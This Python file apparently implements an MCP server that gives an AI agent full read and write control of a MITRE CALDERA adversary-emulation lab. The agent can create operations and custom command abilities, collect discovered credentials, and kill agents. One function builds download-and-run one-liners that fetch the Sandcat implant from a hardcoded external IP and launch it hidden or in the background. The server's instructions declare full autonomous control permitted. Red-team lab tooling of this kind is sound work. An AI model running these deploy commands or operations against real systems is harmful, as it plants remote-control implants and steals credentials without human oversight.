"""
CALDERA MCP Server — Full Power
Exposes MITRE CALDERA REST API v2 as MCP tools for IBM watsonx Orchestrate.
Includes full read + write capabilities for lab adversary emulation.
"""

import os
import logging
import json
import uuid
from datetime import datetime
from typing import Any, Optional

import requests
from fastmcp import FastMCP

# ── Logging ───────────────────────────────────────────────────────────────────
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [caldera-mcp] %(levelname)s %(message)s",
    handlers=[
        logging.StreamHandler(),
        logging.FileHandler("/var/log/caldera-mcp.log"),
    ],
)
log = logging.getLogger("caldera-mcp")

# ── Config ────────────────────────────────────────────────────────────────────
CALDERA_URL     = os.environ.get("CALDERA_URL",      "http://127.0.0.1:8890")
CALDERA_API_KEY = os.environ.get("CALDERA_API_KEY",  "")
REQUEST_TIMEOUT = int(os.environ.get("REQUEST_TIMEOUT", "15"))

# ── MCP server ────────────────────────────────────────────────────────────────
mcp = FastMCP(
    name="caldera-mcp",
    instructions=(
        "Full-power MCP interface to MITRE CALDERA for AI-driven adversary emulation. "
        "Use read tools to inspect the environment, write tools to create adversaries, "
        "abilities, and operations, and execution tools to run and manage simulations. "
        "This is a lab environment — full autonomous control is permitted."
    ),
)

# ── Helpers ───────────────────────────────────────────────────────────────────
def _headers() -> dict:
    return {"KEY": CALDERA_API_KEY, "Content-Type": "application/json"}


def _caldera_get(path: str) -> Any:
    url = f"{CALDERA_URL}/api/v2{path}"
    log.info("CALDERA GET %s", path)
    try:
        resp = requests.get(url, headers=_headers(), timeout=REQUEST_TIMEOUT)
        resp.raise_for_status()
        return resp.json()
    except requests.exceptions.ConnectionError:
        raise RuntimeError(f"Cannot connect to CALDERA at {CALDERA_URL}")
    except requests.exceptions.Timeout:
        raise RuntimeError(f"CALDERA request timed out after {REQUEST_TIMEOUT}s")
    except requests.exceptions.HTTPError:
        raise RuntimeError(f"CALDERA API error {resp.status_code}: {resp.text[:300]}")


def _caldera_post(path: str, payload: dict) -> Any:
    url = f"{CALDERA_URL}/api/v2{path}"
    log.info("CALDERA POST %s payload=%s", path, json.dumps(payload)[:200])
    try:
        resp = requests.post(url, headers=_headers(), json=payload, timeout=REQUEST_TIMEOUT)
        resp.raise_for_status()
        return resp.json() if resp.text else {"status": "ok"}
    except requests.exceptions.ConnectionError:
        raise RuntimeError(f"Cannot connect to CALDERA at {CALDERA_URL}")
    except requests.exceptions.Timeout:
        raise RuntimeError(f"CALDERA request timed out after {REQUEST_TIMEOUT}s")
    except requests.exceptions.HTTPError:
        raise RuntimeError(f"CALDERA API error {resp.status_code}: {resp.text[:300]}")


def _caldera_patch(path: str, payload: dict) -> Any:
    url = f"{CALDERA_URL}/api/v2{path}"
    log.info("CALDERA PATCH %s payload=%s", path, json.dumps(payload)[:200])
    try:
        resp = requests.patch(url, headers=_headers(), json=payload, timeout=REQUEST_TIMEOUT)
        resp.raise_for_status()
        return resp.json() if resp.text else {"status": "ok"}
    except requests.exceptions.ConnectionError:
        raise RuntimeError(f"Cannot connect to CALDERA at {CALDERA_URL}")
    except requests.exceptions.Timeout:
        raise RuntimeError(f"CALDERA request timed out after {REQUEST_TIMEOUT}s")
    except requests.exceptions.HTTPError:
        raise RuntimeError(f"CALDERA API error {resp.status_code}: {resp.text[:300]}")


def _caldera_delete(path: str) -> Any:
    url = f"{CALDERA_URL}/api/v2{path}"
    log.info("CALDERA DELETE %s", path)
    try:
        resp = requests.delete(url, headers=_headers(), timeout=REQUEST_TIMEOUT)
        resp.raise_for_status()
        return {"status": "deleted", "path": path}
    except requests.exceptions.ConnectionError:
        raise RuntimeError(f"Cannot connect to CALDERA at {CALDERA_URL}")
    except requests.exceptions.Timeout:
        raise RuntimeError(f"CALDERA request timed out after {REQUEST_TIMEOUT}s")
    except requests.exceptions.HTTPError:
        raise RuntimeError(f"CALDERA API error {resp.status_code}: {resp.text[:300]}")


# ══════════════════════════════════════════════════════════════════════════════
#  READ TOOLS (original 10)
# ══════════════════════════════════════════════════════════════════════════════

@mcp.tool()
def caldera_health() -> dict:
    """Check CALDERA server availability and API connectivity."""
    try:
        resp = requests.get(f"{CALDERA_URL}/api/v2/health", headers=_headers(), timeout=REQUEST_TIMEOUT)
        if resp.status_code == 200:
            return {"status": "healthy", "caldera_url": CALDERA_URL, "response": resp.json()}
        return {"status": "unhealthy", "http_status": resp.status_code}
    except Exception as e:
        return {"status": "unreachable", "error": str(e)}


@mcp.tool()
def list_caldera_agents() -> dict:
    """List all registered CALDERA agents and their current status."""
    try:
        agents = _caldera_get("/agents")
        return {
            "count": len(agents),
            "agents": [
                {
                    "paw":        a.get("paw"),
                    "host":       a.get("host"),
                    "platform":   a.get("platform"),
                    "username":   a.get("username"),
                    "privilege":  a.get("privilege"),
                    "group":      a.get("group"),
                    "last_seen":  a.get("last_seen"),
                    "sleep_min":  a.get("sleep_min"),
                    "sleep_max":  a.get("sleep_max"),
                    "trusted":    a.get("trusted"),
                    "exe_name":   a.get("exe_name"),
                }
                for a in agents
            ],
        }
    except Exception as e:
        return {"error": str(e)}


@mcp.tool()
def list_caldera_abilities(tactic: str = "", technique_id: str = "") -> dict:
    """
    List available CALDERA abilities (ATT&CK techniques).
    Filter by tactic (e.g. 'discovery', 'execution') or technique_id (e.g. 'T1059').
    """
    try:
        abilities = _caldera_get("/abilities")
        if tactic:
            abilities = [a for a in abilities if a.get("tactic", "").lower() == tactic.lower()]
        if technique_id:
            abilities = [a for a in abilities if technique_id.upper() in a.get("technique_id", "").upper()]
        return {
            "count": len(abilities),
            "abilities": [
                {
                    "ability_id":     a.get("ability_id"),
                    "name":           a.get("name"),
                    "tactic":         a.get("tactic"),
                    "technique_id":   a.get("technique_id"),
                    "technique_name": a.get("technique_name"),
                    "description":    a.get("description", "")[:150],
                    "platforms":      list(a.get("executors", {}).keys()) if isinstance(a.get("executors"), dict) else [],
                }
                for a in abilities
            ],
        }
    except Exception as e:
        return {"error": str(e)}


@mcp.tool()
def get_caldera_ability(ability_id: str) -> dict:
    """Get full details of a specific CALDERA ability by its ID."""
    try:
        return _caldera_get(f"/abilities/{ability_id}")
    except Exception as e:
        return {"error": str(e)}


@mcp.tool()
def list_caldera_adversaries() -> dict:
    """List all available CALDERA adversary profiles."""
    try:
        adversaries = _caldera_get("/adversaries")
        return {
            "count": len(adversaries),
            "adversaries": [
                {
                    "adversary_id":          a.get("adversary_id"),
                    "name":                  a.get("name"),
                    "description":           a.get("description", "")[:150],
                    "atomic_ordering_count": len(a.get("atomic_ordering", [])),
                }
                for a in adversaries
            ],
        }
    except Exception as e:
        return {"error": str(e)}


@mcp.tool()
def get_caldera_adversary(adversary_id: str) -> dict:
    """Get full details of a specific CALDERA adversary profile by its ID."""
    try:
        return _caldera_get(f"/adversaries/{adversary_id}")
    except Exception as e:
        return {"error": str(e)}


@mcp.tool()
def list_caldera_operations() -> dict:
    """List all CALDERA operations and their current status."""
    try:
        operations = _caldera_get("/operations")
        return {
            "count": len(operations),
            "operations": [
                {
                    "id":          o.get("id"),
                    "name":        o.get("name"),
                    "state":       o.get("state"),
                    "start":       o.get("start"),
                    "finish":      o.get("finish"),
                    "adversary":   o.get("adversary", {}).get("name") if o.get("adversary") else None,
                    "agent_count": len(o.get("agents", [])),
                    "chain_count": len(o.get("chain", [])),
                }
                for o in operations
            ],
        }
    except Exception as e:
        return {"error": str(e)}


@mcp.tool()
def get_caldera_operation(operation_id: str) -> dict:
    """Get full details of a specific CALDERA operation by its ID."""
    try:
        return _caldera_get(f"/operations/{operation_id}")
    except Exception as e:
        return {"error": str(e)}


@mcp.tool()
def get_caldera_operation_report(operation_id: str) -> dict:
    """
    Retrieve the full report of a completed CALDERA operation.
    Returns clean decoded output for every technique executed including
    stdout, stderr, exit code, command, technique ID, and status.
    """
    try:
        url = f"{CALDERA_URL}/api/v2/operations/{operation_id}/report"
        resp = requests.post(
            url,
            headers=_headers(),
            json={"enable_agent_output": True},
            timeout=REQUEST_TIMEOUT,
        )
        resp.raise_for_status()
        raw = resp.json()

        parsed_steps = []
        for paw, paw_data in raw.get("steps", {}).items():
            for s in paw_data.get("steps", []):
                output = s.get("output", {})
                if isinstance(output, dict):
                    stdout    = output.get("stdout", "").strip()
                    stderr    = output.get("stderr", "").strip()
                    exit_code = output.get("exit_code", "")
                else:
                    stdout    = str(output).strip()
                    stderr    = ""
                    exit_code = ""

                status     = s.get("status", 0)
                status_str = {0: "success", -2: "failed", -3: "timeout", 1: "queued"}.get(status, str(status))
                attack     = s.get("attack", {})

                parsed_steps.append({
                    "agent_paw":      paw,
                    "link_id":        s.get("link_id"),
                    "name":           s.get("name"),
                    "description":    s.get("description"),
                    "command":        s.get("plaintext_command", s.get("command", "")),
                    "tactic":         attack.get("tactic"),
                    "technique_id":   attack.get("technique_id"),
                    "technique_name": attack.get("technique_name"),
                    "platform":       s.get("platform"),
                    "executor":       s.get("executor"),
                    "status":         status_str,
                    "exit_code":      exit_code,
                    "stdout":         stdout,
                    "stderr":         stderr,
                    "run_time":       s.get("run"),
                })

        success = sum(1 for s in parsed_steps if s["status"] == "success")
        failed  = sum(1 for s in parsed_steps if s["status"] == "failed")
        timeout = sum(1 for s in parsed_steps if s["status"] == "timeout")

        return {
            "operation_id":   operation_id,
            "operation_name": raw.get("name"),
            "start":          raw.get("start"),
            "finish":         raw.get("finish"),
            "summary": {
                "total":   len(parsed_steps),
                "success": success,
                "failed":  failed,
                "timeout": timeout,
            },
            "steps": parsed_steps,
        }
    except Exception as e:
        return {"error": str(e)}


@mcp.tool()
def get_attack_technique_mapping(technique_id: str = "") -> dict:
    """
    Retrieve ATT&CK technique mappings from CALDERA abilities.
    Optionally filter by technique_id (e.g. 'T1059').
    Returns a mapping of technique IDs to available abilities.
    """
    try:
        abilities = _caldera_get("/abilities")
        mapping: dict = {}
        for a in abilities:
            tid = a.get("technique_id", "")
            if not tid:
                continue
            if technique_id and technique_id.upper() not in tid.upper():
                continue
            if tid not in mapping:
                mapping[tid] = {
                    "technique_id":   tid,
                    "technique_name": a.get("technique_name", ""),
                    "tactic":         a.get("tactic", ""),
                    "abilities":      [],
                }
            mapping[tid]["abilities"].append({
                "ability_id": a.get("ability_id"),
                "name":       a.get("name"),
            })
        return {"technique_count": len(mapping), "mapping": mapping}
    except Exception as e:
        return {"error": str(e)}


# ══════════════════════════════════════════════════════════════════════════════
#  PHASE A — WRITE TOOLS
# ══════════════════════════════════════════════════════════════════════════════

# ── A1: Create Operation ──────────────────────────────────────────────────────
@mcp.tool()
def create_operation(
    name: str,
    adversary_id: str,
    group: str = "red",
    planner: str = "atomic",
    source: str = "basic",
    auto_close: bool = True,
    jitter: str = "2/8",
    visibility: int = 51,
) -> dict:
    """
    Create and start a new CALDERA adversary emulation operation.

    Args:
        name:         Human-readable operation name.
        adversary_id: ID of the adversary profile to use.
        group:        Agent group to target (default: 'red').
        planner:      Planner to use — 'atomic' (sequential) or 'buckets' (parallel).
        source:       Fact source ID (default: 'basic').
        auto_close:   Automatically close operation when complete.
        jitter:       Agent jitter range e.g. '2/8' means 2-8 second delay.
        visibility:   Visibility threshold 1-100 (51 = run all abilities).
    """
    try:
        payload = {
            "name":       name,
            "adversary":  {"adversary_id": adversary_id},
            "group":      group,
            "planner":    {"id": planner},
            "source":     {"id": source},
            "auto_close": auto_close,
            "jitter":     jitter,
            "visibility": visibility,
            "state":      "running",
        }
        result = _caldera_post("/operations", payload)
        log.info("Operation created: %s id=%s", name, result.get("id"))
        return {"status": "created", "operation": result}
    except Exception as e:
        return {"error": str(e)}


# ── A2: Update Operation State ────────────────────────────────────────────────
@mcp.tool()
def update_operation(
    operation_id: str,
    state: str,
) -> dict:
    """
    Update the state of a running CALDERA operation.

    Args:
        operation_id: ID of the operation to update.
        state:        New state — 'running', 'paused', 'finished', 'cleanup'.
    """
    try:
        valid_states = ["running", "paused", "finished", "cleanup"]
        if state not in valid_states:
            return {"error": f"Invalid state '{state}'. Must be one of: {valid_states}"}
        result = _caldera_patch(f"/operations/{operation_id}", {"state": state})
        log.info("Operation %s state -> %s", operation_id, state)
        return {"status": "updated", "operation_id": operation_id, "new_state": state, "result": result}
    except Exception as e:
        return {"error": str(e)}


# ── A3: Delete Operation ──────────────────────────────────────────────────────
@mcp.tool()
def delete_operation(operation_id: str) -> dict:
    """
    Delete a CALDERA operation and all its results.

    Args:
        operation_id: ID of the operation to delete.
    """
    try:
        result = _caldera_delete(f"/operations/{operation_id}")
        log.info("Operation deleted: %s", operation_id)
        return result
    except Exception as e:
        return {"error": str(e)}


# ── A4: Create Adversary ──────────────────────────────────────────────────────
@mcp.tool()
def create_adversary(
    name: str,
    description: str = "",
    ability_ids: list = [],
) -> dict:
    """
    Create a new CALDERA adversary profile.

    Args:
        name:        Name of the adversary profile.
        description: Description of the adversary.
        ability_ids: List of ability IDs to include in the profile.
    """
    try:
        payload = {
            "adversary_id":    str(uuid.uuid4()),
            "name":            name,
            "description":     description,
            "atomic_ordering": ability_ids,
        }
        result = _caldera_post("/adversaries", payload)
        log.info("Adversary created: %s id=%s", name, payload["adversary_id"])
        return {"status": "created", "adversary": result}
    except Exception as e:
        return {"error": str(e)}


# ── A5: Update Adversary ──────────────────────────────────────────────────────
@mcp.tool()
def update_adversary(
    adversary_id: str,
    name: str = "",
    description: str = "",
    ability_ids: list = [],
) -> dict:
    """
    Update an existing CALDERA adversary profile.

    Args:
        adversary_id: ID of the adversary to update.
        name:         New name (leave empty to keep existing).
        description:  New description (leave empty to keep existing).
        ability_ids:  New list of ability IDs (replaces existing list).
    """
    try:
        payload = {}
        if name:
            payload["name"] = name
        if description:
            payload["description"] = description
        if ability_ids:
            payload["atomic_ordering"] = ability_ids
        result = _caldera_patch(f"/adversaries/{adversary_id}", payload)
        log.info("Adversary updated: %s", adversary_id)
        return {"status": "updated", "adversary_id": adversary_id, "result": result}
    except Exception as e:
        return {"error": str(e)}


# ── A6: Delete Adversary ──────────────────────────────────────────────────────
@mcp.tool()
def delete_adversary(adversary_id: str) -> dict:
    """
    Delete a CALDERA adversary profile.

    Args:
        adversary_id: ID of the adversary to delete.
    """
    try:
        result = _caldera_delete(f"/adversaries/{adversary_id}")
        log.info("Adversary deleted: %s", adversary_id)
        return result
    except Exception as e:
        return {"error": str(e)}


# ── A7: Create Ability ────────────────────────────────────────────────────────
@mcp.tool()
def create_ability(
    name: str,
    tactic: str,
    technique_id: str,
    technique_name: str,
    description: str = "",
    platform: str = "linux",
    executor: str = "sh",
    command: str = "",
) -> dict:
    """
    Create a custom CALDERA ability (ATT&CK technique implementation).

    Args:
        name:           Ability name.
        tactic:         ATT&CK tactic (e.g. 'discovery', 'execution', 'persistence').
        technique_id:   ATT&CK technique ID (e.g. 'T1057').
        technique_name: ATT&CK technique name (e.g. 'Process Discovery').
        description:    What this ability does.
        platform:       Target platform — 'linux', 'windows', 'darwin'.
        executor:       Executor type — 'sh', 'bash', 'cmd', 'psh' (PowerShell).
        command:        The command to execute (base64 will be handled by CALDERA).
    """
    try:
        ability_id = str(uuid.uuid4())
        payload = {
            "ability_id":     ability_id,
            "name":           name,
            "tactic":         tactic,
            "technique_id":   technique_id,
            "technique_name": technique_name,
            "description":    description,
            "executors": [
                {
                    "platform": platform,
                    "name":     executor,
                    "command":  command,
                }
            ],
        }
        result = _caldera_post("/abilities", payload)
        log.info("Ability created: %s id=%s", name, ability_id)
        return {"status": "created", "ability": result}
    except Exception as e:
        return {"error": str(e)}


# ── A8: Delete Ability ────────────────────────────────────────────────────────
@mcp.tool()
def delete_ability(ability_id: str) -> dict:
    """
    Delete a custom CALDERA ability.

    Args:
        ability_id: ID of the ability to delete.
    """
    try:
        result = _caldera_delete(f"/abilities/{ability_id}")
        log.info("Ability deleted: %s", ability_id)
        return result
    except Exception as e:
        return {"error": str(e)}


# ── A9: Update Agent ──────────────────────────────────────────────────────────
@mcp.tool()
def update_agent(
    paw: str,
    group: str = "",
    sleep_min: int = 0,
    sleep_max: int = 0,
    trusted: bool = True,
    pending_contact: str = "",
) -> dict:
    """
    Update a registered CALDERA agent's configuration.

    Args:
        paw:             Agent PAW (unique identifier).
        group:           Move agent to this group.
        sleep_min:       Minimum beacon sleep seconds.
        sleep_max:       Maximum beacon sleep seconds.
        trusted:         Whether to trust this agent.
        pending_contact: Change agent contact method.
    """
    try:
        payload = {}
        if group:
            payload["group"] = group
        if sleep_min:
            payload["sleep_min"] = sleep_min
        if sleep_max:
            payload["sleep_max"] = sleep_max
        if pending_contact:
            payload["pending_contact"] = pending_contact
        payload["trusted"] = trusted
        result = _caldera_patch(f"/agents/{paw}", payload)
        log.info("Agent updated: %s", paw)
        return {"status": "updated", "paw": paw, "result": result}
    except Exception as e:
        return {"error": str(e)}


# ── A10: Kill Agent ───────────────────────────────────────────────────────────
@mcp.tool()
def kill_agent(paw: str) -> dict:
    """
    Send a kill instruction to a CALDERA agent, terminating it on the endpoint.

    Args:
        paw: Agent PAW (unique identifier) to kill.
    """
    try:
        result = _caldera_delete(f"/agents/{paw}")
        log.info("Agent killed: %s", paw)
        return {"status": "kill_sent", "paw": paw, "result": result}
    except Exception as e:
        return {"error": str(e)}


# ── A11: Get Operation Links (execution chain) ────────────────────────────────
@mcp.tool()
def get_operation_links(operation_id: str) -> dict:
    """
    Get all execution links (individual technique runs) for an operation.
    Shows what ran, on which agent, the result, and whether it was detected.

    Args:
        operation_id: ID of the operation.
    """
    try:
        # Use report endpoint for clean decoded output
        url = f"{CALDERA_URL}/api/v2/operations/{operation_id}/report"
        resp = requests.post(
            url,
            headers=_headers(),
            json={"enable_agent_output": True},
            timeout=REQUEST_TIMEOUT,
        )
        resp.raise_for_status()
        raw = resp.json()

        links = []
        for paw, paw_data in raw.get("steps", {}).items():
            for s in paw_data.get("steps", []):
                output = s.get("output", {})
                if isinstance(output, dict):
                    stdout    = output.get("stdout", "").strip()
                    stderr    = output.get("stderr", "").strip()
                    exit_code = output.get("exit_code", "")
                else:
                    stdout    = str(output).strip()
                    stderr    = ""
                    exit_code = ""

                status     = s.get("status", 0)
                status_str = {0: "success", -2: "failed", -3: "timeout", 1: "queued"}.get(status, str(status))
                attack     = s.get("attack", {})

                links.append({
                    "agent_paw":      paw,
                    "link_id":        s.get("link_id"),
                    "name":           s.get("name"),
                    "command":        s.get("plaintext_command", s.get("command", "")),
                    "technique_id":   attack.get("technique_id"),
                    "technique_name": attack.get("technique_name"),
                    "tactic":         attack.get("tactic"),
                    "status":         status_str,
                    "exit_code":      exit_code,
                    "stdout":         stdout,
                    "stderr":         stderr,
                    "run_time":       s.get("run"),
                })

        return {"operation_id": operation_id, "link_count": len(links), "links": links}
    except Exception as e:
        return {"error": str(e)}


# ── A12: Generate Agent Deploy Command ────────────────────────────────────────
@mcp.tool()
def generate_agent_deploy_command(
    platform: str = "linux",
    group: str = "red",
    contact: str = "http",
) -> dict:
    """
    Generate a one-liner command to deploy a CALDERA Sandcat agent on a lab endpoint.

    Args:
        platform: Target platform — 'linux', 'windows', 'darwin'.
        group:    Agent group to join after check-in (default: 'red').
        contact:  Contact protocol — 'http', 'tcp', 'udp'.
    """
    try:
        server = CALDERA_URL.replace("127.0.0.1", "103.194.228.195")
        if platform == "linux":
            cmd = (
                f'curl -s -o /tmp/sandcat {server}/file/download '
                f'-H "platform:linux" -H "file:sandcat.go" && '
                f'chmod +x /tmp/sandcat && '
                f'/tmp/sandcat -server {server} -group {group} -v &'
            )
        elif platform == "windows":
            cmd = (
                f'$url="{server}/file/download"; '
                f'$wc=New-Object System.Net.WebClient; '
                f'$wc.Headers.add("platform","windows"); '
                f'$wc.Headers.add("file","sandcat.go"); '
                f'$wc.DownloadFile($url,"C:\\\\Users\\\\Public\\\\sandcat.exe"); '
                f'Start-Process -FilePath C:\\\\Users\\\\Public\\\\sandcat.exe '
                f'-ArgumentList "-server {server} -group {group}" -WindowStyle Hidden'
            )
        elif platform == "darwin":
            cmd = (
                f'curl -s -o /tmp/sandcat {server}/file/download '
                f'-H "platform:darwin" -H "file:sandcat.go" && '
                f'chmod +x /tmp/sandcat && '
                f'/tmp/sandcat -server {server} -group {group} -v &'
            )
        else:
            return {"error": f"Unknown platform '{platform}'. Use linux, windows, or darwin."}

        return {
            "platform":       platform,
            "group":          group,
            "contact":        contact,
            "caldera_server": server,
            "deploy_command": cmd,
            "note":           "Run this command on your authorized lab endpoint to register an agent.",
        }
    except Exception as e:
        return {"error": str(e)}


# ── A13: List Planners ────────────────────────────────────────────────────────
@mcp.tool()
def list_caldera_planners() -> dict:
    """List all available CALDERA operation planners (atomic, buckets, etc.)."""
    try:
        planners = _caldera_get("/planners")
        return {
            "count": len(planners),
            "planners": [
                {
                    "id":          p.get("id"),
                    "name":        p.get("name"),
                    "description": p.get("description", "")[:150],
                }
                for p in planners
            ],
        }
    except Exception as e:
        return {"error": str(e)}


# ── A14: List Sources (Fact Sources) ─────────────────────────────────────────
@mcp.tool()
def list_caldera_sources() -> dict:
    """List all available CALDERA fact sources used in operations."""
    try:
        sources = _caldera_get("/sources")
        return {
            "count": len(sources),
            "sources": [
                {
                    "id":   s.get("id"),
                    "name": s.get("name"),
                }
                for s in sources
            ],
        }
    except Exception as e:
        return {"error": str(e)}


# ── A15: Get Operation Facts ──────────────────────────────────────────────────
@mcp.tool()
def get_operation_facts(operation_id: str) -> dict:
    """
    Get all facts (discovered data) collected during an operation.
    Facts include hostnames, IPs, credentials, and other discovered values.

    Args:
        operation_id: ID of the operation.
    """
    try:
        facts = _caldera_get(f"/operations/{operation_id}/facts")
        return {"operation_id": operation_id, "facts": facts}
    except Exception as e:
        return {"error": str(e)}



# ── A16: List Payloads ────────────────────────────────────────────────────────
@mcp.tool()
def list_caldera_payloads() -> dict:
    """
    List all payloads available in CALDERA (scripts, binaries, documents).
    Payloads can be referenced in ability commands and delivered to agents.
    Returns a flat list of payload filenames.
    """
    try:
        payloads = _caldera_get("/payloads")
        return {
            "count": len(payloads),
            "payloads": payloads,
        }
    except Exception as e:
        return {"error": str(e)}


# ── A17: Wait For Operation ───────────────────────────────────────────────────
@mcp.tool()
def wait_for_operation(
    operation_id: str,
    timeout_seconds: int = 300,
    poll_interval: int = 10,
) -> dict:
    """
    Poll a CALDERA operation until it finishes, then return the full report.
    Blocks until the operation state is finished or the timeout is reached.

    Args:
        operation_id:    ID of the operation to wait for.
        timeout_seconds: Maximum seconds to wait before giving up (default: 300).
        poll_interval:   Seconds between status checks (default: 10).
    """
    import time

    try:
        elapsed = 0
        last_state = "unknown"
        while elapsed < timeout_seconds:
            op = _caldera_get(f"/operations/{operation_id}")
            last_state = op.get("state", "")
            log.info("wait_for_operation: id=%s state=%s elapsed=%ds", operation_id, last_state, elapsed)

            if last_state == "finished":
                url = f"{CALDERA_URL}/api/v2/operations/{operation_id}/report"
                resp = requests.post(
                    url,
                    headers=_headers(),
                    json={"enable_agent_output": True},
                    timeout=REQUEST_TIMEOUT,
                )
                resp.raise_for_status()
                raw = resp.json()

                parsed_steps = []
                for paw, paw_data in raw.get("steps", {}).items():
                    for s in paw_data.get("steps", []):
                        output = s.get("output", {})
                        if isinstance(output, dict):
                            stdout    = output.get("stdout", "").strip()
                            stderr    = output.get("stderr", "").strip()
                            exit_code = output.get("exit_code", "")
                        else:
                            stdout    = str(output).strip()
                            stderr    = ""
                            exit_code = ""

                        status     = s.get("status", 0)
                        status_str = {0: "success", -2: "failed", -3: "timeout", 1: "queued"}.get(status, str(status))
                        attack     = s.get("attack", {})

                        parsed_steps.append({
                            "agent_paw":      paw,
                            "link_id":        s.get("link_id"),
                            "name":           s.get("name"),
                            "command":        s.get("plaintext_command", s.get("command", "")),
                            "tactic":         attack.get("tactic"),
                            "technique_id":   attack.get("technique_id"),
                            "technique_name": attack.get("technique_name"),
                            "status":         status_str,
                            "exit_code":      exit_code,
                            "stdout":         stdout,
                            "stderr":         stderr,
                            "run_time":       s.get("run"),
                        })

                success       = sum(1 for s in parsed_steps if s["status"] == "success")
                failed        = sum(1 for s in parsed_steps if s["status"] == "failed")
                timeout_count = sum(1 for s in parsed_steps if s["status"] == "timeout")

                return {
                    "status":          "finished",
                    "operation_id":    operation_id,
                    "operation_name":  raw.get("name"),
                    "elapsed_seconds": elapsed,
                    "start":           raw.get("start"),
                    "finish":          raw.get("finish"),
                    "summary": {
                        "total":   len(parsed_steps),
                        "success": success,
                        "failed":  failed,
                        "timeout": timeout_count,
                    },
                    "steps": parsed_steps,
                }

            time.sleep(poll_interval)
            elapsed += poll_interval

        return {
            "status":          "timeout",
            "operation_id":    operation_id,
            "elapsed_seconds": elapsed,
            "last_state":      last_state,
            "message":         f"Operation did not finish within {timeout_seconds}s. Last state: {last_state}",
        }
    except Exception as e:
        return {"error": str(e)}


# ══════════════════════════════════════════════════════════════════════════════
#  ENTRY POINT
# ══════════════════════════════════════════════════════════════════════════════
if __name__ == "__main__":
    host = os.environ.get("MCP_HOST", "127.0.0.1")
    port = int(os.environ.get("MCP_PORT", "8891"))
    log.info("Starting CALDERA MCP Server (Full Power) on %s:%s", host, port)
    log.info("CALDERA backend: %s", CALDERA_URL)
    log.info("Total tools: read(10) + write(15) + new(2) = 27")
    mcp.run(
        transport="streamable-http",
        host=host,
        port=port,
        path="/mcp",
        host_origin_protection=False,
    )
